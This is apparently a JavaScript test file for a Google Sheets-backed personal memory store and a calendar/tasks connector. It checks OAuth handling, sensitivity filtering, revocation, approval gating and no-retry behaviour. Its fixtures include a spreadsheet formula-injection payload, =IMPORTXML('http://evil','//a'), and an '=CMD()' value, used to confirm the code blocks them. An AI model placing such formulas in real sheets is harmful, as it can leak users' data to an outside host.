import test from "node:test";
import assert from "node:assert/strict";
import {
  createGoogleOAuthClient,
  createLiveGoogleCalendarTasks,
  createLiveGoogleMemoryCore
} from "../src/index.js";

test("M4-08 P0: Google OAuth client caches token, deduplicates refresh, and fails closed on invalid_grant", async () => {
  let tokenCalls = 0;
  let nowMs = Date.UTC(2026, 3, 10, 1, 0, 0);

  const oauth = createGoogleOAuthClient({
    clientId: "syn-client-id",
    clientSecret: "syn-client-value",
    refreshToken: "syn-refresh-value",
    now: () => nowMs,
    fetchFn: async (url) => {
      assert.equal(url, "https://oauth2.googleapis.com/token");
      tokenCalls += 1;
      return new Response(JSON.stringify({ access_token: `tok_${tokenCalls}`, expires_in: 3600 }), { status: 200 });
    }
  });

  const [t1, t2] = await Promise.all([oauth.getAccessToken(), oauth.getAccessToken()]);
  assert.equal(t1, "tok_1");
  assert.equal(t2, "tok_1");
  assert.equal(tokenCalls, 1);

  const revokedOauth = createGoogleOAuthClient({
    clientId: "syn-client-id",
    clientSecret: "syn-client-value",
    refreshToken: "syn-revoked",
    fetchFn: async () => new Response(JSON.stringify({ error: "invalid_grant" }), { status: 400 })
  });

  await assert.rejects(() => revokedOauth.getAccessToken(), (err) => err.code === "GOOGLE_OAUTH_REAUTH_REQUIRED");
  assert.equal(revokedOauth.isReauthRequired(), true);
});

test("M4-01 & M4-08 P0: Live Google Memory Core filters revoked/prohibited/formula/secret rows and writes RAW", async () => {
  const appendedUrls = [];
  const oauth = { getAccessToken: async () => "syn_access_tok", invalidate() {} };

  const memory = createLiveGoogleMemoryCore({
    oauthClient: oauth,
    spreadsheetId: "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789",
    fetchFn: async (url, init = {}) => {
      if (init.method === "POST") {
        appendedUrls.push(url);
        return new Response(JSON.stringify({ updates: { updatedRows: 1 } }), { status: 200 });
      }
      if (url.includes("MEMORIES")) {
        return new Response(
          JSON.stringify({
            values: [
              ["memory_id", "category", "subject", "attribute", "key", "value", "confirmation_status", "sensitivity_level", "is_revoked", "version", "entity_id", "last_verified_at", "source_label"],
              ["mem_ok_1", "project_dev", "sonseo", "stack", "sonseo.stack", "Cloudflare Workers + D1", "confirmed", "non_sensitive", "FALSE", "1", "", "2026-04-01T00:00:00Z", "Live Sheet"],
              ["mem_revoked", "project_dev", "sonseo", "old", "sonseo.old", "revoked note", "confirmed", "non_sensitive", "TRUE", "1", "", "2026-04-01T00:00:00Z", "Live Sheet"],
              ["mem_prohib", "credentials", "sonseo", "pw", "sonseo.pw", "should never appear", "confirmed", "prohibited", "FALSE", "1", "", "2026-04-01T00:00:00Z", "Live Sheet"],
              ["mem_formula", "project_dev", "sonseo", "bad", "sonseo.bad", "=IMPORTXML('http://evil','//a')", "confirmed", "non_sensitive", "FALSE", "1", "", "2026-04-01T00:00:00Z", "Live Sheet"]
            ]
          }),
          { status: 200 }
        );
      }
      return new Response(JSON.stringify({ values: [] }), { status: 200 });
    }
  });

  const res = await memory.retrieveContext({ query: "Cloudflare", maxSensitivity: "non_sensitive", targetSurface: "external_ai" });
  assert.equal(res.ok, true);
  assert.equal(res.items.length, 1);
  assert.equal(res.items[0].memory_id, "mem_ok_1");

  const candRes = await memory.createCandidate({
    category: "project_dev",
    subject: "sonseo",
    attribute: "m4_note",
    value: "Live Sheets candidate test",
    sensitivity_level: "non_sensitive"
  });
  assert.equal(candRes.ok, true);
  assert.equal(appendedUrls.length, 1);
  assert.match(appendedUrls[0], /valueInputOption=RAW/);
});

test("M4-08 P0 regression: H-1 revoke updates MEMORIES row, H-2 blocks CREDENTIALS/downgrade, H-3 enforces cap, M-2 blocks formula metadata", async () => {
  const sheetRows = [
    ["memory_id", "category", "subject", "attribute", "key", "value", "confirmation_status", "sensitivity_level", "is_revoked", "version", "entity_id", "last_verified_at", "source_label"],
    ["mem_rev_1", "project_dev", "sonseo", "item1", "sonseo.item1", "Alpha Cloudflare note", "confirmed", "non_sensitive", "FALSE", "1", "", "2026-04-01T00:00:00Z", "Sheet"],
    ["mem_upper_cred", "CREDENTIALS", "sonseo", "pw", "sonseo.pw", "Alpha uppercase cred", "confirmed", "non_sensitive", "FALSE", "1", "", "2026-04-01T00:00:00Z", "Sheet"],
    ["mem_fin_down", "finance", "sonseo", "bank", "sonseo.bank", "Alpha downgraded finance", "confirmed", "non_sensitive", "FALSE", "1", "", "2026-04-01T00:00:00Z", "Sheet"],
    ["mem_cap_2", "project_dev", "sonseo", "item2", "sonseo.item2", "Alpha second note", "confirmed", "non_sensitive", "FALSE", "1", "", "2026-04-01T00:00:00Z", "Sheet"]
  ];
  const oauth = { getAccessToken: async () => "syn_access_tok", invalidate() {} };

  const memory = createLiveGoogleMemoryCore({
    oauthClient: oauth,
    spreadsheetId: "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789",
    fetchFn: async (url, init = {}) => {
      if (init.method === "PUT" && decodeURIComponent(url).includes("MEMORIES!A2:M2")) {
        const body = JSON.parse(init.body);
        sheetRows[1] = body.values[0];
        return new Response(JSON.stringify({ updatedRows: 1 }), { status: 200 });
      }
      if (init.method === "POST") {
        return new Response(JSON.stringify({ updates: { updatedRows: 1 } }), { status: 200 });
      }
      if (url.includes("MEMORIES")) {
        return new Response(JSON.stringify({ values: sheetRows }), { status: 200 });
      }
      return new Response(JSON.stringify({ values: [] }), { status: 200 });
    }
  });

  // H-2 + H-3: external_ai only gets non_sensitive (finance downgraded row blocked, CREDENTIALS blocked), topK=1 enforced
  const r1 = await memory.retrieveContext({ query: "Alpha", maxSensitivity: "non_sensitive", targetSurface: "external_ai", topK: 1 });
  assert.equal(r1.ok, true);
  assert.equal(r1.items.length, 1);
  assert.equal(r1.items[0].memory_id, "mem_rev_1");

  // M-2: formula injection in reason rejected
  const badMeta = await memory.revokeMemory({ memoryId: "mem_rev_1", reason: "=CMD()", approved: true });
  assert.equal(badMeta.ok, false);
  assert.equal(badMeta.code, "INVALID_AUDIT_METADATA");

  // H-1: revoke updates MEMORIES row and excludes from subsequent retrieval
  const rev = await memory.revokeMemory({ memoryId: "mem_rev_1", reason: "owner_revoke", approved: true });
  assert.equal(rev.ok, true);
  const r2 = await memory.retrieveContext({ query: "Alpha", maxSensitivity: "non_sensitive", targetSurface: "external_ai" });
  assert.equal(r2.items.some((i) => i.memory_id === "mem_rev_1"), false);
  assert.equal(r2.items.length, 1);
  assert.equal(r2.items[0].memory_id, "mem_cap_2");
});

test("M4-03 & M4-08 P0: Live Calendar/Tasks enforces approvalId + single-shot no-retry on 5xx", async () => {
  let postCalls = 0;
  const oauth = { getAccessToken: async () => "syn_access_tok", invalidate() {} };

  const ws = createLiveGoogleCalendarTasks({
    oauthClient: oauth,
    fetchFn: async (url, init = {}) => {
      if (init.method === "POST") {
        postCalls += 1;
        return new Response(JSON.stringify({ error: "backend_error" }), { status: 503 });
      }
      if (url.includes("/calendar/v3/")) {
        return new Response(
          JSON.stringify({
            items: [{ id: "gcal_1", summary: "오전 집중", start: { dateTime: "2026-04-10T10:00:00+09:00" }, end: { dateTime: "2026-04-10T11:00:00+09:00" } }]
          }),
          { status: 200 }
        );
      }
      return new Response(JSON.stringify({ items: [{ id: "gtask_1", title: "테스트 할 일", status: "needsAction" }] }), { status: 200 });
    }
  });

  const events = await ws.listEventsByDate("2026-04-10");
  assert.equal(events.length, 1);
  assert.equal(events[0].start, "10:00");

  const unapproved = await ws.addApprovedEvent({ summary: "무승인 일정", idempotencyKey: "idem_1" });
  assert.equal(unapproved.ok, false);
  assert.equal(unapproved.code, "APPROVAL_REQUIRED");
  assert.equal(postCalls, 0);

  const uncertain = await ws.addApprovedEvent({
    summary: "승인 일정",
    approvalId: "appr_test_1",
    idempotencyKey: "idem_2"
  });
  assert.equal(uncertain.ok, false);
  assert.equal(uncertain.code, "PROVIDER_WRITE_UNCERTAIN_NO_RETRY");
  assert.equal(postCalls, 1, "Must NEVER auto-retry uncertain 5xx external writes");
});


test("M4-01 v4 schema: CANDIDATES reads review_status & proposed_value, hides already-approved rows, and writes header-aligned 21-col rows", async () => {
  const v4CandHeaders = [
    "candidate_id", "idempotency_key", "target_memory_id", "expected_base_version", "action_type",
    "category", "sub_category", "key", "proposed_value", "entity_id",
    "source_id", "recorded_at", "valid_from", "valid_until", "sensitivity_level",
    "proposed_policy_id", "review_status", "conflict_id", "created_at", "reviewed_at", "reviewer_note"
  ];
  const v4MemHeaders = [
    "memory_id", "category", "sub_category", "key", "value", "entity_id", "source_id",
    "recorded_at", "valid_from", "valid_until", "confirmation_status", "version",
    "storage_allowed", "sensitivity_level", "access_policy_id", "is_revoked",
    "updated_at", "updated_by", "notes"
  ];
  const candRows = [
    v4CandHeaders,
    [
      "cand_old_approved", "idem_1", "mem_1", "1", "create",
      "project_dev", "arch", "self.arch", "이미 승인된 과거 기억", "",
      "src_v4", "2026-11-26T00:00:00Z", "", "", "non_sensitive",
      "POL_DEV", "approved", "", "2026-11-26T00:00:00Z", "2026-11-26T01:00:00Z", "ok"
    ],
    [
      "cand_new_pending", "idem_2", "", "", "create",
      "profile_preference", "coffee", "self.coffee", "아침엔 따뜻한 아메리카노 선호", "",
      "src_web", "2026-12-01T00:00:00Z", "", "", "personal",
      "POL_PERSONAL", "pending", "", "2026-12-01T00:00:00Z", "", ""
    ]
  ];
  const updatedPayloads = [];
  const appendedMemRows = [];

  const oauthClient = { async getAccessToken() { return "tok_test"; }, invalidate() {} };
  const fetchFn = async (url, init = {}) => {
    const u = String(url);
    if (init.method === "GET" && u.includes("CANDIDATES")) {
      return new Response(JSON.stringify({ values: candRows }), { status: 200 });
    }
    if (init.method === "GET" && u.includes("MEMORIES")) {
      return new Response(JSON.stringify({ values: [v4MemHeaders] }), { status: 200 });
    }
    if (init.method === "PUT" && u.includes("CANDIDATES")) {
      updatedPayloads.push({ url: u, row: JSON.parse(init.body).values[0] });
      return new Response(JSON.stringify({ updatedRows: 1 }), { status: 200 });
    }
    if (init.method === "POST" && u.includes("MEMORIES")) {
      appendedMemRows.push(JSON.parse(init.body).values[0]);
      return new Response(JSON.stringify({ updates: { updatedRows: 1 } }), { status: 200 });
    }
    return new Response(JSON.stringify({ ok: true }), { status: 200 });
  };

  const core = createLiveGoogleMemoryCore({
    oauthClient,
    spreadsheetId: "1234567890abcdef_test",
    fetchFn,
    now: () => Date.parse("2026-12-01T15:00:00Z")
  });

  const pending = await core.listCandidates({ status: "pending" });
  assert.equal(pending.length, 1, "Already-approved v4 rows must not appear as pending");
  assert.equal(pending[0].candidate_id, "cand_new_pending");
  assert.equal(pending[0].value, "아침엔 따뜻한 아메리카노 선호");

  const res = await core.reviewCandidate({ candidateId: "cand_new_pending", decision: "approve" });
  assert.equal(res.ok, true);
  assert.equal(updatedPayloads.length, 1);
  assert.equal(updatedPayloads[0].row.length, 21, "Must preserve all 21 v4 columns");
  assert.equal(updatedPayloads[0].row[8], "아침엔 따뜻한 아메리카노 선호");
  assert.equal(updatedPayloads[0].row[16], "approved");
  assert.match(updatedPayloads[0].url, /A3%3AU3|A3:U3/);

  assert.equal(appendedMemRows.length, 1);
  assert.equal(appendedMemRows[0].length, 19, "Must align to 19 v4 MEMORIES columns");
  assert.equal(appendedMemRows[0][4], "아침엔 따뜻한 아메리카노 선호");
  assert.equal(appendedMemRows[0][10], "confirmed");
  assert.equal(appendedMemRows[0][15], "FALSE");
});


test("M4-01 live retrieveContext returns verified_items/needs_confirmation_items contract required by CoreEngine.searchMemory", async () => {
  const memRows = [
    ["memory_id", "category", "sub_category", "key", "value", "entity_id", "source_id", "recorded_at", "valid_from", "valid_until", "confirmation_status", "version", "storage_allowed", "sensitivity_level", "access_policy_id", "is_revoked", "updated_at", "updated_by", "notes"],
    ["mem_fresh", "profile_preference", "coffee", "self.coffee", "아침엔 따뜻한 아메리카노", "", "src_1", "2026-11-26T00:00:00Z", "", "", "confirmed", "1", "TRUE", "personal", "POL_1", "FALSE", "2026-11-26T00:00:00Z", "owner", ""],
    ["mem_stale", "project_dev", "os", "self.os", "SONSEO OS 초기 설계", "", "src_1", "2024-01-01T00:00:00Z", "", "", "confirmed", "1", "TRUE", "non_sensitive", "POL_2", "FALSE", "2024-01-01T00:00:00Z", "owner", ""]
  ];
  const oauthClient = { async getAccessToken() { return "tok_test"; }, invalidate() {} };
  const fetchFn = async (url) => {
    if (String(url).includes("MEMORIES")) return new Response(JSON.stringify({ values: memRows }), { status: 200 });
    return new Response(JSON.stringify({ values: [] }), { status: 200 });
  };
  const core = createLiveGoogleMemoryCore({
    oauthClient,
    spreadsheetId: "1234567890abcdef_test",
    fetchFn,
    now: () => Date.parse("2026-12-01T15:00:00Z")
  });
  const res = await core.retrieveContext({ query: "", maxItems: 10, maxSensitivity: "personal", targetSurface: "local_owner" });
  assert.equal(res.ok, true);
  assert.equal(Array.isArray(res.verified_items), true);
  assert.equal(Array.isArray(res.needs_confirmation_items), true);
  assert.equal(res.verified_items.length, 1);
  assert.equal(res.verified_items[0].memory_id, "mem_fresh");
  assert.equal(res.needs_confirmation_items.length, 1);
  assert.equal(res.needs_confirmation_items[0].memory_id, "mem_stale");
});
